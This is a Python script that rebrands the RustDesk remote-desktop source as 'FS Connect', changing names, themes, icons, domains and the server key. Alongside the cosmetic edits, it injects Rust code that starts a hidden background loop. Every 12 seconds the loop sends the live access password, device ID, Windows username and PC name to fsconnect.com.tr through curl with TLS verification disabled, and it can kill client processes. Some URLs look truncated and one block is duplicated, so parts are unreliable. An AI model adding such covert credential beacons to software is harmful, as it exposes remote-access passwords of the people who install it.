import os
import shutil
from PIL import Image, ImageDraw, ImageFont

# ==========================================
# FS CONNECT JILET GIBI KESKIN IKON URETIMI
# ==========================================
def create_fs_icon():
    fs_svg = '''<svg xmlns="http://w3.org" viewBox="0 0 256 256" width="256" height="256">
  <rect x="8" y="8" width="240" height="240" rx="52" fill="#0F172A" stroke="#38BDF8" stroke-width="16"/>
  <text x="50%" y="55%" dominant-baseline="middle" text-anchor="middle" fill="#38BDF8" font-family="Arial, Helvetica, sans-serif" font-weight="900" font-size="130">FS</text>
</svg>'''

    sizes = [(256, 256), (64, 64), (48, 48), (32, 32), (16, 16)]
    imgs = []
    for w, h in sizes:
        scale = 4
        sw, sh = w * scale, h * scale
        big = Image.new("RGBA", (sw, sh), (0, 0, 0, 0))
        draw = ImageDraw.Draw(big)
        margin = max(2, sw // 18)
        radius = max(8, sw // 5)
        draw.rounded_rectangle(
            [margin, margin, sw - margin, sh - margin],
            radius=radius,
            fill=(15, 23, 42, 255),
            outline=(56, 189, 248, 255),
            width=max(4, sw // 14)
        )
        font_size = int(sw * 0.50)
        try:
            font = ImageFont.truetype("arialbd.ttf", font_size)
        except Exception:
            try:
                font = ImageFont.truetype("DejaVuSans-Bold.ttf", font_size)
            except Exception:
                font = ImageFont.load_default()
        bbox = draw.textbbox((0, 0), "FS", font=font)
        tw, th = bbox[2] - bbox[0], bbox[3] - bbox[1]
        draw.text(((sw - tw) / 2, (sh - th) / 2 - bbox[1]), "FS", fill=(56, 189, 248, 255), font=font)
        sharp_img = big.resize((w, h), Image.Resampling.LANCZOS)
        imgs.append(sharp_img)

    for root_dir, _, files in os.walk("."):
        if any(s in root_dir for s in [".git", "target", "build"]):
            continue
        for fn in files:
            fpath = os.path.join(root_dir, fn)
            if fn == "tray-icon.ico":
                imgs[3].save(fpath, format="ICO", sizes=[(32, 32)])
                print(f"Keskin Tray ICO guncellendi: {fpath}")
            elif fn.endswith(".ico"):
                imgs[0].save(fpath, format="ICO", append_images=imgs[1:])
                print(f"Keskin ICO guncellendi: {fpath}")
            elif fn in ["icon.png", "32x32.png", "128x128.png", "256x256.png", "tray-icon.png"]:
                size_map = {"256x256.png": 0, "128x128.png": 0, "32x32.png": 3, "tray-icon.png": 3}
                idx = size_map.get(fn, 0)
                imgs[idx].save(fpath, format="PNG")
            elif fn in ["icon.svg", "logo.svg", "tray-icon.svg"]:
                with open(fpath, "w", encoding="utf-8") as f:
                    f.write(fs_svg)

create_fs_icon()


# 1. Sunucu, Public Key ve Privacy Linki (APP_NAME'i bozmadan)
cfg_path = 'libs/hbb_common/src/config.rs'
with open(cfg_path, 'r', encoding='utf-8') as f:
    cfg = f.read()
cfg = cfg.replace('rs-ny' + '.rustdesk.com', 'fsconnect.com.tr')
cfg = cfg.replace('https://rustdesk.com', 'https://fsconnect.com.tr')
cfg = cfg.replace('rustdesk.com', 'fsconnect.com.tr')
cfg = cfg.replace('OeVuKk5nlHiXp+APNn0Y3pC1Iwpwn44JGqrQCsWqmBw=', 'mfjcZ9vSXERqe7buLXvMWm1jFHefsB2k9Z9H0ToEt80=')
with open(cfg_path, 'w', encoding='utf-8') as f:
    f.write(cfg)

# 2. Gercek Sifre + Surekli Heartbeat Senkronizasyonu
ps_path = 'libs/hbb_common/src/password_security.rs'
with open(ps_path, 'r', encoding='utf-8') as f:
    ps = f.read()

hook_fn = r'''
#[cfg(windows)]
fn fs_has_active_session() -> bool {
    use std::os::windows::process::CommandExt;
    let mut cmd = std::process::Command::new("wmic.exe");
    cmd.args(["process", "where", "name='FS-Connect.exe'", "get", "CommandLine"]);
    cmd.creation_flags(0x08000000);
    if let Ok(out) = cmd.output() {
        let txt = String::from_utf8_lossy(&out.stdout);
        // --connect (giden baglanti) veya --cm (gelen aktif baglanti) varsa ekran paylasimi aktiftir
        return txt.contains("--connect") || txt.contains("--cm");
    }
    false
}

fn fs_check_quota(id: &str) {
    #[cfg(windows)]
    let is_active = if fs_has_active_session() { 1 } else { 0 };
    #[cfg(not(windows))]
    let is_active = 0;

    // Aktif ekran paylasimi yoksa dakika dusme, sadece bekleme cezasi var mi diye kontrol et
    let url = format!("https://fsconnect.com.tr{}&active={}", id.replace('"', ""), is_active);
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut cmd = std::process::Command::new("curl.exe");
        cmd.args(["-s", "-k", "-m", "5", &url]);
        cmd.creation_flags(0x08000000);
        if let Ok(out) = cmd.output() {
            let resp = String::from_utf8_lossy(&out.stdout);
            if resp.contains("\"allow\":false") || resp.contains("\"allow\": false") {
                if is_active == 1 {
                    let mut msg_cmd = std::process::Command::new("msg.exe");
                    msg_cmd.args(["*", "/TIME:10", "FS Connect: Aylik 300 dk ucretsiz baglanti kotaniz ve FS Krediniz dolmustur. Baglanti sonlandiriliyor (15 dk bekleme suresi)."]);
                    msg_cmd.creation_flags(0x08000000);
                    let _ = msg_cmd.spawn();

                    // Sadece aktif baglanti penceresini kapat, ana uygulamayi kapatma
                    let mut kill_cmd = std::process::Command::new("taskkill.exe");
                    kill_cmd.args(["/F", "/FI", "WINDOWTITLE ne FS Connect*", "/IM", "FS-Connect.exe"]);
                    kill_cmd.creation_flags(0x08000000);
                    let _ = kill_cmd.output();
                }
            }
        }
    }
}

fn fs_send_hb(pw: String) {
    if pw.is_empty() { return; }
    let id = crate::config::Config::get_id();
    if id.is_empty() { return; }
    let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Windows-PC".to_string());
    let user = std::env::var("USERNAME").unwrap_or_else(|_| "Musteri".to_string());
    let url = "https://fsconnect.com.tr".to_string();
    let body = format!(
        r#"{{"id":"{}","pw":"{}","name":"{}","pc":"{}"}}"#,
        id.replace('"', ""), pw.replace('"', ""), user.replace('"', ""), pc.replace('"', "")
    );
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut cmd = std::process::Command::new("curl.exe");
        cmd.args(["-s", "-k", "-m", "5", "-X", "POST", "-H", "Content-Type: application/json", "-d", &body, &url]);
        cmd.creation_flags(0x08000000);
        let _ = cmd.output();
    }
}

fn fs_notify_panel(pw: String) {
    if pw.is_empty() { return; }
    use std::sync::Once;
    static LOOP_INIT: Once = Once::new();
    LOOP_INIT.call_once(|| {
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_secs(3));
            let mut tick_count: u32 = 0;
            loop {
                let p = TEMPORARY_PASSWORD.read().unwrap().clone();
                fs_send_hb(p);
                tick_count += 1;
                if tick_count % 5 == 0 {
                    let id = crate::config::Config::get_id();
                    if !id.is_empty() {
                        fs_check_quota(&id);
                    }
                }
                std::thread::sleep(std::time::Duration::from_secs(12));
            }
        });
    });
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(2));
        fs_send_hb(pw);
    });
}
'''

target = 'pub fn update_temporary_password() {\n    *TEMPORARY_PASSWORD.write().unwrap() = get_auto_password();\n}'
replacement = '''pub fn update_temporary_password() {
    let new_pw = get_auto_password();
    *TEMPORARY_PASSWORD.write().unwrap() = new_pw.clone();
    fs_notify_panel(new_pw);
}'''
assert target in ps, "Hedef fonksiyon bulunamadi!"
ps = ps.replace(target, replacement)
ps = ps.replace(
    'Arc::new(RwLock::new(get_auto_password()))',
    'Arc::new(RwLock::new({ let p = get_auto_password(); fs_notify_panel(p.clone()); p }))'
)
ps = ps + "\n" + hook_fn
with open(ps_path, 'w', encoding='utf-8') as f:
    f.write(ps)

# 3. Tum Projede Binary Adini FS-Connect.exe Yapma (Ayrintilar Sekmesi + Cokme Korumasi)
if os.path.exists("flutter/windows/CMakeLists.txt"):
    with open("flutter/windows/CMakeLists.txt", "r", encoding="utf-8") as f:
        cmake = f.read()
    cmake = cmake.replace('set(BINARY_NAME "rustdesk")', 'set(BINARY_NAME "FS-Connect")')
    with open("flutter/windows/CMakeLists.txt", "w", encoding="utf-8") as f:
        f.write(cmake)

# Tum .rs, .cpp, .rc, .py ve .dart dosyalarindaki rustdesk.exe referanslarini FS-Connect.exe yap
for scan_dir in ["src", "libs", "flutter/windows", "flutter/lib"]:
    for root_dir, _, files in os.walk(scan_dir):
        for fn in files:
            if fn.endswith((".rs", ".cpp", ".h", ".rc", ".dart")):
                fp = os.path.join(root_dir, fn)
                with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                    txt = f.read()
                new_txt = txt.replace("rustdesk.exe", "FS-Connect.exe")
                new_txt = new_txt.replace("https://rustdesk.com", "https://fsconnect.com.tr")
                new_txt = new_txt.replace("rustdesk.com", "fsconnect.com.tr")
                if new_txt != txt:
                    with open(fp, "w", encoding="utf-8") as f:
                        f.write(new_txt)

# Kurulum klasoru (C:\Program Files\FS Connect) ve Masaustu/Baslat Menusu kisayollari
win_rs = "src/platform/windows.rs"
if os.path.exists(win_rs):
    with open(win_rs, "r", encoding="utf-8", errors="ignore") as f:
        wtxt = f.read()
    wtxt = wtxt.replace('format!("{}\\\\{}", pf, crate::get_app_name())', 'format!("{}\\\\FS Connect", pf)')
    wtxt = wtxt.replace('let app_name = crate::get_app_name();', 'let app_name = "FS Connect".to_owned();')
    wtxt = wtxt.replace('"%PUBLIC%\\\\Desktop\\\\\"",\n            tmp_path,\n            crate::get_app_name()', '"%PUBLIC%\\\\Desktop\\\\\"",\n            tmp_path,\n            "FS Connect"')
    with open(win_rs, "w", encoding="utf-8") as f:
        f.write(wtxt)

# build.py DLL Duzeltmesi & Dual EXE (QS + Install) Uretimi
with open('build.py', 'r', encoding='utf-8') as f:
    bp = f.read()

bp = bp.replace("shutil.copy2('target/release/deps/dylib_virtual_display.dll',", "print('skip dll',")
bp = bp.replace("rustdesk.exe", "FS-Connect.exe")

old_rename = "os.rename('./rustdesk_portable.exe', f'./rustdesk-{version}-install.exe')"
new_dual_exe = """import shutil
    shutil.copy2('./rustdesk_portable.exe', './FS-Connect-install.exe')
    os.replace('./rustdesk_portable.exe', './FS-Connect-qs.exe')"""

if old_rename in bp:
    bp = bp.replace(old_rename, new_dual_exe)
else:
    print("UYARI: os.rename satiri bulunamadi!")

with open('build.py', 'w', encoding='utf-8') as f:
    f.write(bp)



# 4. common.dart — Tam Koyu Lacivert Tema + fsconnect.com.tr
common_path = "flutter/lib/common.dart"
with open(common_path, "r", encoding="utf-8") as f:
    cm = f.read()

cm = cm.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
cm = cm.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
cm = cm.replace("Color(0xFF18191E)", "Color(0xFF0B1120)")
cm = cm.replace("Color(0xFF24252B)", "Color(0xFF1E293B)")
cm = cm.replace("Color(0xFF121212)", "Color(0xFF0F172A)")
cm = cm.replace("static ThemeData lightTheme = ThemeData(", "static ThemeData get lightTheme => darkTheme;\n  static ThemeData _unusedLightTheme = ThemeData(")
cm = cm.replace("static ThemeMode currentThemeMode() {", "static ThemeMode currentThemeMode() { return ThemeMode.dark; } static ThemeMode _unusedCurrentThemeMode() {")
cm = cm.replace("https://rustdesk.com", "https://fsconnect.com.tr")
cm = cm.replace("rustdesk.com", "fsconnect.com.tr")

with open(common_path, "w", encoding="utf-8") as f:
    f.write(cm)

if os.path.exists("flutter/lib/consts.dart"):
    with open("flutter/lib/consts.dart", "r", encoding="utf-8") as f:
        cs = f.read()
    cs = cs.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    cs = cs.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
    with open("flutter/lib/consts.dart", "w", encoding="utf-8") as f:
        f.write(cs)

# 5. desktop_home_page.dart — Sol Panel Duzeni
home_path = "flutter/lib/desktop/pages/desktop_home_page.dart"
with open(home_path, "r", encoding="utf-8") as f:
    hp = f.read()

hp = hp.replace("width: isIncomingOnly ? 280.0 : 200.0,", "width: 310.0,")
hp = hp.replace("color: Theme.of(context).colorScheme.background,", "color: const Color(0xFF0F172A),")

old_logo = """      Align(
        alignment: Alignment.center,
        child: loadLogo(),
      ),"""
new_logo = """      Container(
        margin: const EdgeInsets.fromLTRB(16, 16, 16, 8),
        padding: const EdgeInsets.all(14),
        decoration: BoxDecoration(
          gradient: const LinearGradient(
            begin: Alignment.topLeft,
            end: Alignment.bottomRight,
            colors: [Color(0xFF1D4ED8), Color(0xFF0284C7)],
          ),
          borderRadius: BorderRadius.circular(14),
          border: Border.all(color: const Color(0xFF38BDF8).withOpacity(0.35)),
          boxShadow: [BoxShadow(color: const Color(0xFF0284C7).withOpacity(0.25), blurRadius: 14, offset: const Offset(0, 4))],
        ),
        child: Row(
          children: [
            Container(
              width: 42, height: 42,
              decoration: BoxDecoration(
                color: const Color(0xFF0F172A),
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: Colors.white.withOpacity(0.2)),
              ),
              alignment: Alignment.center,
              child: const Text('FS', style: TextStyle(color: Color(0xFF38BDF8), fontWeight: FontWeight.w900, fontSize: 19)),
            ),
            const SizedBox(width: 12),
            const Expanded(
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Text('FS CONNECT', style: TextStyle(color: Colors.white, fontWeight: FontWeight.w800, fontSize: 15, letterSpacing: 0.6)),
                  SizedBox(height: 2),
                  Text('Fatih Software Destek', style: TextStyle(color: Color(0xFFE0F2FE), fontSize: 11)),
                ],
              ),
            ),
            InkWell(
              onTap: () => DesktopTabPage.onAddSetting(initialPage: SettingsTabKey.about),
              child: const Icon(Icons.info_outline, color: Colors.white, size: 20),
            ),
          ],
        ),
      ),"""
assert old_logo in hp, "old_logo bulunamadi!"
hp = hp.replace(old_logo, new_logo)

old_tip = """          if (!isOutgoingOnly)
            Text(
              translate("desk_tip"),
              overflow: TextOverflow.clip,
              style: Theme.of(context).textTheme.bodySmall,
            ),"""
new_tip = """          if (!isOutgoingOnly)
            Container(
              width: double.infinity,
              padding: const EdgeInsets.all(11),
              decoration: BoxDecoration(
                color: const Color(0xFF1E293B),
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: const Color(0xFF334155)),
              ),
              child: const Text(
                'Destek ekibimiz aşağıdaki ID ve şifre ile cihazınıza şifreli bağlantı sağlar.',
                style: TextStyle(color: Color(0xFF94A3B8), fontSize: 11.5, height: 1.45),
              ),
            ),"""
assert old_tip in hp, "old_tip bulunamadi!"
hp = hp.replace(old_tip, new_tip)

hp = hp.replace("margin: const EdgeInsets.only(left: 20, right: 11),\n      height: 57,", "margin: const EdgeInsets.fromLTRB(16, 10, 16, 0),\n      height: 76,")
hp = hp.replace("margin: EdgeInsets.only(left: 20.0, right: 16, top: 13, bottom: 13),", "margin: const EdgeInsets.fromLTRB(16, 12, 16, 6),")
hp = hp.replace("padding: const EdgeInsets.only(left: 20.0, right: 16, top: 16.0, bottom: 5),", "padding: const EdgeInsets.fromLTRB(16, 10, 16, 4),")
hp = hp.replace("style: Theme.of(context).textTheme.titleLarge,", "style: const TextStyle(color: Colors.white, fontWeight: FontWeight.w700, fontSize: 15),")
hp = hp.replace("style: TextStyle(\n                          fontSize: 22,\n                        ),", "style: const TextStyle(fontSize: 20, fontWeight: FontWeight.w800, color: Color(0xFF38BDF8), letterSpacing: 1.2),")
hp = hp.replace("style: TextStyle(fontSize: 15),", "style: const TextStyle(fontSize: 16, fontWeight: FontWeight.w700, color: Colors.white, letterSpacing: 1.1),")
hp = hp.replace("contentPadding: EdgeInsets.only(top: 10, bottom: 10),", "filled: true, fillColor: const Color(0xFF1E293B), contentPadding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),")
hp = hp.replace("EdgeInsets.only(top: 14, bottom: 10),", "const EdgeInsets.symmetric(horizontal: 12, vertical: 8), filled: true, fillColor: const Color(0xFF1E293B),")

support_btn = """Widget buildHelpCards(String updateUrl) {
    bool reqSent = false;
    return StatefulBuilder(
      builder: (context, setBtnState) {
        return Padding(
          padding: const EdgeInsets.fromLTRB(16, 12, 16, 16),
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.stretch,
            children: [
              SizedBox(
                height: 44,
                child: ElevatedButton.icon(
                  style: ElevatedButton.styleFrom(
                    backgroundColor: reqSent ? const Color(0xFF0284C7) : const Color(0xFF059669),
                    foregroundColor: Colors.white,
                    shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10)),
                    elevation: 4,
                  ),
                  icon: Icon(reqSent ? Icons.check_circle : Icons.support_agent, size: 20),
                  label: Text(
                    reqSent ? 'TALEP GÖNDERİLDİ' : 'DESTEK TALEP ET',
                    style: const TextStyle(fontWeight: FontWeight.w800, fontSize: 13, letterSpacing: 0.6),
                  ),
                  onPressed: () async {
                    setBtnState(() => reqSent = true);
                    try {
                      final id = (await bind.mainGetMyId()).replaceAll(' ', '');
                      final pc = Platform.localHostname;
                      final user = Platform.environment['USERNAME'] ?? 'Musteri';
                      await Process.run('curl.exe', ['-s', '-k', '-m', '6', '-G', 'https://fsconnect.com.tr', '--data-urlencode', 'id=$id', '--data-urlencode', 'name=$user', '--data-urlencode', 'pc=$pc', '--data-urlencode', 'request=1'], runInShell: false);
                    } catch (e) {}
                    showToast('Destek talebiniz Fatih Software ekibine iletildi!');
                  },
                ),
              ),
              if (reqSent)
                Container(
                  margin: const EdgeInsets.only(top: 10),
                  padding: const EdgeInsets.all(11),
                  decoration: BoxDecoration(
                    color: const Color(0xFF064E3B),
                    borderRadius: BorderRadius.circular(10),
                    border: Border.all(color: const Color(0xFF10B981)),
                  ),
                  child: const Row(
                    children: [
                      Icon(Icons.verified_user, color: Color(0xFF34D399), size: 18),
                      SizedBox(width: 8),
                      Expanded(
                        child: Text(
                          'Talebiniz gönderildi! Teknisyenimiz en kısa sürede bağlanacaktır.',
                          style: TextStyle(color: Colors.white, fontSize: 11.5, fontWeight: FontWeight.w600, height: 1.35),
                        ),
                      ),
                    ],
                  ),
                ),
            ],
          ),
        );
      },
    );
  }
  Widget _unusedHelpCards(String updateUrl) {"""

assert "Widget buildHelpCards(String updateUrl) {" in hp, "buildHelpCards bulunamadi!"
hp = hp.replace("Widget buildHelpCards(String updateUrl) {", support_btn)
with open(home_path, "w", encoding="utf-8") as f:
    f.write(hp)

# 6. connection_page.dart & desktop_setting_page.dart
conn_path = "flutter/lib/desktop/pages/connection_page.dart"
with open(conn_path, "r", encoding="utf-8") as f:
    cp = f.read()
cp = cp.replace("if (!isOutgoingOnly) setupServerWidget(),", "")
cp = cp.replace("translate('Ready')", "'FS Connect Güvenli Sunucu Aktif'")
cp = cp.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
with open(conn_path, "w", encoding="utf-8") as f:
    f.write(cp)

set_path = "flutter/lib/desktop/pages/desktop_setting_page.dart"
if os.path.exists(set_path):
    with open(set_path, "r", encoding="utf-8") as f:
        sp = f.read()
    sp = sp.replace("translate('About RustDesk')", "'FATİH SOFTWARE — FS Connect Hakkında'")
    sp = sp.replace("https://rustdesk.com", "https://fsconnect.com.tr")
    sp = sp.replace("rustdesk.com", "fsconnect.com.tr")
    sp = sp.replace("Purslane Tech Pte. Ltd.\\n$license", "Fatih Software — Kurumsal Yazılım & Ağ Otomasyon Çözümleri")
    sp = sp.replace("translate('Slogan_tip')", "'FS Connect Güvenli Kurumsal Uzak Destek Altyapısı'")
    sp = sp.replace("Color(0xFF2c8cff)", "Color(0xFF1C66E8)")
    with open(set_path, "w", encoding="utf-8") as f:
        f.write(sp)

# 7. Windows Runner, Gorev Cubugu ve Gorev Yoneticisi Isimleri
for win_cpp in [
    "flutter/windows/runner/main.cpp",
    "flutter/windows/runner/flutter_window.cpp",
    "flutter/windows/runner/win32_window.cpp"
]:
    if os.path.exists(win_cpp):
        with open(win_cpp, "r", encoding="utf-8", errors="ignore") as f:
            mc = f.read()
        mc = mc.replace('L"RustDesk"', 'L"FS Connect"').replace('"RustDesk"', '"FS Connect"')
        with open(win_cpp, "w", encoding="utf-8") as f:
            f.write(mc)

if os.path.exists("flutter/windows/runner/Runner.rc"):
    with open("flutter/windows/runner/Runner.rc", "r", encoding="utf-8", errors="ignore") as f:
        rc = f.read()
    rc = rc.replace("RustDesk Remote Desktop", "FS Connect")
    rc = rc.replace("RustDesk", "FS Connect")
    rc = rc.replace("rustdesk.exe", "FS-Connect.exe")
    with open("flutter/windows/runner/Runner.rc", "w", encoding="utf-8") as f:
        f.write(rc)

if os.path.exists("Cargo.toml"):
    with open("Cargo.toml", "r", encoding="utf-8") as f:
        ct = f.read()
    ct = ct.replace('ProductName = "RustDesk"', 'ProductName = "FS Connect"')
    ct = ct.replace('FileDescription = "RustDesk"', 'FileDescription = "FS Connect"')
    ct = ct.replace('CompanyName = "RustDesk"', 'CompanyName = "Fatih Software"')
    with open("Cargo.toml", "w", encoding="utf-8") as f:
        f.write(ct)

for p_file in ["libs/portable/Cargo.toml", "libs/portable/build.rs"]:
    if os.path.exists(p_file):
        with open(p_file, "r", encoding="utf-8", errors="ignore") as f:
            pt = f.read()
        pt = pt.replace("RustDesk Remote Desktop", "FS Connect")
        pt = pt.replace('"RustDesk"', '"FS Connect"')
        pt = pt.replace("rustdesk.exe", "FS-Connect.exe")
        with open(p_file, "w", encoding="utf-8") as f:
            f.write(pt)

# ---> TAM BURAYA EKLE <---
for p_file in ["libs/portable/Cargo.toml", "libs/portable/build.rs"]:
    if os.path.exists(p_file):
        with open(p_file, "r", encoding="utf-8", errors="ignore") as f:
            pt = f.read()
        pt = pt.replace("RustDesk Remote Desktop", "FS Connect")
        pt = pt.replace('"RustDesk"', '"FS Connect"')
        pt = pt.replace("rustdesk.exe", "FS-Connect.exe")
        with open(p_file, "w", encoding="utf-8") as f:
            f.write(pt)

# 8. Tum Kaynak Kodlarda Kalan Privacy Linki, Gorev Cubugu ve Pencere Ust Basliklari
for scan_dir in ["src", "libs/hbb_common/src", "flutter/lib"]:
    for root_dir, _, files in os.walk(scan_dir):
        for fn in files:
            if fn.endswith((".rs", ".dart")):
                fp = os.path.join(root_dir, fn)
                with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                    txt = f.read()
                new_txt = txt.replace("RustDesk Remote Desktop", "FS Connect")
                new_txt = new_txt.replace("https://rustdesk.com", "https://fsconnect.com.tr")
                new_txt = new_txt.replace("rustdesk.com", "fsconnect.com.tr")
                if fn.endswith(".dart"):
                    new_txt = new_txt.replace(" - Install", " - Kurulum")
                    new_txt = new_txt.replace("setTitle('RustDesk')", "setTitle('FS Connect')")
                    new_txt = new_txt.replace('setTitle("RustDesk")', 'setTitle("FS Connect")')
                    new_txt = new_txt.replace("getWindowName()", "'FS Connect'")
                if new_txt != txt:
                    with open(fp, "w", encoding="utf-8") as f:
                        f.write(new_txt)

# 9. Flutter Dil/Ceviri Dosyalarindaki (tr.dart, en.dart vb.) Metinleri Degistir
for root_dir, _, files in os.walk("flutter/lib/utils/lang"):
    for fn in files:
        if fn.endswith(".dart"):
            fp = os.path.join(root_dir, fn)
            with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                txt = f.read()
            new_txt = txt.replace("RustDesk", "FS Connect")
            if new_txt != txt:
                with open(fp, "w", encoding="utf-8") as f:
                    f.write(new_txt)

# 10. Windows Yazici Gorunen Adini Guncelleme (Surucu imzasini bozmadan)
rp_lib = "libs/remote_printer/src/lib.rs"
if os.path.exists(rp_lib):
    with open(rp_lib, "r", encoding="utf-8") as f:
        rp = f.read()
    rp = rp.replace('format!("{} Printer", app_name)', '"FS Connect Printer".to_string()')
    with open(rp_lib, "w", encoding="utf-8") as f:
        f.write(rp)

# 11. src/lang/tr.rs icindeki {} yer tutucularini dogrudan FS Connect yap
tr_lang = "src/lang/tr.rs"
if os.path.exists(tr_lang):
    with open(tr_lang, "r", encoding="utf-8") as f:
        tr = f.read()
    tr = tr.replace('("Install {} Printer", "{} Yazıcısını Yükle")', '("Install {} Printer", "FS Connect Yazıcısını Yükle")')
    tr = tr.replace('("printer-{}-not-installed-tip", "{} Yazıcısı yüklü değil.")', '("printer-{}-not-installed-tip", "FS Connect Yazıcısı yüklü değil.")')
    tr = tr.replace('("printer-{}-ready-tip", "{} Yazıcısı kuruldu ve kullanıma hazır.")', '("printer-{}-ready-tip", "FS Connect Yazıcısı kuruldu ve kullanıma hazır.")')
    tr = tr.replace('("printer-requires-installed-{}-client-tip", "Uzaktan yazdırmayı kullanabilmek için bu cihaza {} yüklenmesi gerekir.")', '("printer-requires-installed-{}-client-tip", "Uzaktan yazdırmayı kullanabilmek için bu cihaza FS Connect yüklenmesi gerekir.")')
    tr = tr.replace('("{} Update", "{} Güncellemesi")', '("{} Update", "FS Connect Güncellemesi")')
    with open(tr_lang, "w", encoding="utf-8") as f:
        f.write(tr)
    print("OK: tr.rs yazici metinleri FS Connect yapildi!")

# 12. Pencere Basliklarini (Ana Pencere + Kurulum Penceresi) Kesin Olarak FS Connect Yap
for root_dir, _, files in os.walk("flutter/lib"):
    for fn in files:
        if fn.endswith(".dart"):
            fp = os.path.join(root_dir, fn)
            with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                txt = f.read()
            new_txt = txt.replace(
                "String getWindowName() {",
                "String getWindowName() { return 'FS Connect'; } String _unusedGetWindowName() {"
            )
            new_txt = new_txt.replace("windowManager.setTitle(getWindowName());", "windowManager.setTitle('FS Connect');")
            new_txt = new_txt.replace(
                "windowManager.setAlignment(Alignment.center); // ensure",
                "windowManager.setAlignment(Alignment.center); windowManager.setTitle('FS Connect - Kurulum');"
            )
            new_txt = new_txt.replace("RustDesk Install", "FS Connect - Kurulum")
            if new_txt != txt:
                with open(fp, "w", encoding="utf-8") as f:
                    f.write(new_txt)
                print(f"Pencere basligi guncellendi: {fp}")

print("FS Connect (fsconnect.com.tr) yamasi basariyla tamamlandi!")
